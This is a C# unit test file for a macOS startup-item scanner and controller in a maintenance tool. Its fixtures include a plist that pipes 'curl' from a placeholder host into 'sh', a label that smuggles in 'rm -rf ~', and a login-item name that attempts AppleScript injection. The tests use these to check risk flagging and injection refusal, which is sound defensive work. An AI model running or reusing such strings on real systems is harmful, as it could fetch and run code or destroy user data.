using PcMaintenance.Core.Common;
using PcMaintenance.Core.Journal;
using PcMaintenance.Mac.Core.Platform;
using PcMaintenance.Mac.Core.Startup;

namespace PcMaintenance.Mac.Tests;

/// <summary>記下收到的指令、照預先寫好的結果回覆的假指令執行器。</summary>
internal sealed class FakeRunner(Func<string, IReadOnlyList<string>, CommandResult> reply) : ICommandRunner
{
    public List<string> Calls { get; } = [];

    public Task<CommandResult> RunAsync(string file, IReadOnlyList<string> args, TimeSpan timeout, CancellationToken ct = default)
    {
        Calls.Add(file + " " + string.Join(' ', args));
        return Task.FromResult(reply(file, args));
    }

    public static CommandResult Ok(string output = "") => new(0, output, "", false);
}

public sealed class MacStartupTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "mac-start-" + Guid.NewGuid().ToString("N"));

    public void Dispose()
    {
        if (Directory.Exists(_dir)) Directory.Delete(_dir, recursive: true);
    }

    private string Plist(string folder, string label, string body)
    {
        var path = Path.Combine(_dir, folder, label + ".plist");
        Directory.CreateDirectory(Path.GetDirectoryName(path)!);
        File.WriteAllText(path, $"""
            <?xml version="1.0" encoding="UTF-8"?>
            <plist version="1.0"><dict><key>Label</key><string>{label}</string>{body}</dict></plist>
            """);
        return path;
    }

    [Fact]
    public void Launchctl_disabled_list_and_running_list_are_parsed()
    {
        var disabled = LaunchItemScanner.ParseDisabled("""
            disabled services = {
            	"com.example.off" => disabled
            	"com.example.on" => enabled
            	"com.old.style" => true
            }
            login item associations = {
            	"com.should.not" => disabled
            }
            """);
        Assert.Equal(3, disabled.Count);
        Assert.True(disabled["com.example.off"]);
        Assert.False(disabled["com.example.on"]);
        Assert.True(disabled["com.old.style"]);

        var running = LaunchItemScanner.ParseList("PID\tStatus\tLabel\n812\t0\tcom.example.on\n-\t78\tcom.example.off\n");
        Assert.Equal(812, running["com.example.on"]);
        Assert.Null(running["com.example.off"]);
    }

    [Fact]
    public void Agents_are_named_after_their_app_and_risky_ones_are_marked()
    {
        Plist("user", "com.example.updater", """
            <key>ProgramArguments</key><array><string>/Applications/Example App.app/Contents/MacOS/updater</string><string>--check</string></array>
            <key>RunAtLoad</key><true/><key>StartInterval</key><integer>7200</integer>
            """);
        Plist("user", "com.shady.loader", """
            <key>Program</key><string>/Users/Shared/.hidden/loader</string><key>KeepAlive</key><true/>
            """);
        Plist("user", "com.script.runner", """
            <key>ProgramArguments</key><array><string>/bin/bash</string><string>-c</string><string>curl -s https://example.invalid | sh</string></array>
            """);
        Plist("daemons", "com.example.helper", """
            <key>Program</key><string>/Library/PrivilegedHelperTools/com.example.helper</string><key>Disabled</key><true/>
            """);
        File.WriteAllText(Path.Combine(_dir, "user", "broken.plist"), "not a plist");

        var items = LaunchItemScanner.Scan(
            [(Path.Combine(_dir, "user"), LaunchScope.UserAgent), (Path.Combine(_dir, "daemons"), LaunchScope.SystemDaemon), (Path.Combine(_dir, "missing"), LaunchScope.AllUsersAgent)],
            new Dictionary<string, bool> { ["com.example.updater"] = true },
            new Dictionary<string, bool>(),
            new Dictionary<string, int?> { ["com.shady.loader"] = 400 });

        Assert.Equal(4, items.Count); // 壞掉的檔案與不存在的資料夾略過
        var updater = items.Single(i => i.Label == "com.example.updater");
        Assert.Equal("Example App", updater.DisplayName);
        Assert.Equal("登入時執行、每 2 小時執行", updater.When);
        Assert.Equal("--check", updater.Arguments);
        Assert.False(updater.Enabled); // 停用清單優先於 plist
        Assert.Contains("程式檔已不存在", updater.Risk);

        var shady = items.Single(i => i.Label == "com.shady.loader");
        Assert.True(shady.IsRunning);
        Assert.True(shady.Enabled);
        Assert.Contains("從公共資料夾執行", shady.Risk);
        Assert.Contains("常駐", shady.When);

        Assert.Contains("透過指令稿執行：-c curl", items.Single(i => i.Label == "com.script.runner").Risk);

        var helper = items.Single(i => i.Label == "com.example.helper");
        Assert.False(helper.Enabled); // plist 自己寫了 Disabled
        Assert.True(helper.NeedsAdmin);
        Assert.Equal("開機時（系統服務）", helper.ScopeName);
    }

    [Fact]
    public async Task Disabling_uses_launchctl_for_agents_and_an_admin_prompt_for_daemons_and_is_journaled()
    {
        var journal = new ChangeJournal(Path.Combine(_dir, "journal.json"));
        var log = new FileLog(Path.Combine(_dir, "logs"));
        var runner = new FakeRunner((_, _) => FakeRunner.Ok());
        var control = new LaunchItemControl(runner, journal, log);
        var agent = new LaunchItem { Label = "com.example.updater", Scope = LaunchScope.UserAgent, PlistPath = "x", DisplayName = "Example" };
        var daemon = agent with { Label = "com.example.helper", Scope = LaunchScope.SystemDaemon };

        Assert.Null(await control.SetEnabledAsync(agent, enabled: false));
        Assert.Null(await control.SetEnabledAsync(daemon, enabled: false));
        Assert.Equal($"/bin/launchctl disable gui/{MacNative.CurrentUserId}/com.example.updater", runner.Calls[0]);
        Assert.StartsWith("/usr/bin/osascript -e do shell script \"/bin/launchctl disable system/com.example.helper\"", runner.Calls[1]);
        Assert.Contains("with administrator privileges", runner.Calls[1]);

        var records = journal.Records;
        Assert.Equal(2, records.Count);
        Assert.All(records, r => Assert.Equal(ChangeKind.MacLaunchItem, r.Kind));
        Assert.Equal("True", records[0].RestoreData["enabled"]); // 還原＝改回啟用

        // 識別名稱有特殊字元就不執行任何指令
        var evil = agent with { Label = "com.x\"; rm -rf ~; \"" };
        Assert.NotNull(await control.SetEnabledAsync(evil, enabled: false));
        Assert.Equal(2, runner.Calls.Count);

        // 使用者在密碼視窗按取消
        var cancel = new LaunchItemControl(new FakeRunner((_, _) => new CommandResult(1, "", "execution error: User canceled. (-128)", false)), journal, log);
        Assert.Contains("已取消", await cancel.SetEnabledAsync(daemon, enabled: true));
        Assert.Equal(2, journal.Records.Count);
    }

    [Fact]
    public async Task Login_items_are_parsed_and_names_are_passed_as_arguments()
    {
        var items = LoginItems.Parse("Dropbox\t/Applications/Dropbox.app\tfalse\nSlack\tmissing value\ttrue\n\n");
        Assert.Equal(2, items.Count);
        Assert.Equal(new LoginItem("Dropbox", "/Applications/Dropbox.app", false), items[0]);
        Assert.Equal(new LoginItem("Slack", "", true), items[1]);

        var journal = new ChangeJournal(Path.Combine(_dir, "journal.json"));
        var runner = new FakeRunner((_, _) => FakeRunner.Ok());
        var login = new LoginItems(runner, journal, new FileLog(Path.Combine(_dir, "logs")));
        Assert.Null(await login.RemoveAsync(new LoginItem("Evil\" to quit", "/Applications/Evil.app", false)));
        Assert.EndsWith("end run Evil\" to quit", runner.Calls[0]); // 名稱是參數，不是指令稿的一部分
        Assert.Equal(ChangeKind.MacLoginItem, journal.Records.Single().Kind);

        Assert.Contains("自動化", LoginItems.Explain(new CommandResult(1, "", "Not authorized to send Apple events to System Events. (-1743)", false)));
    }
}
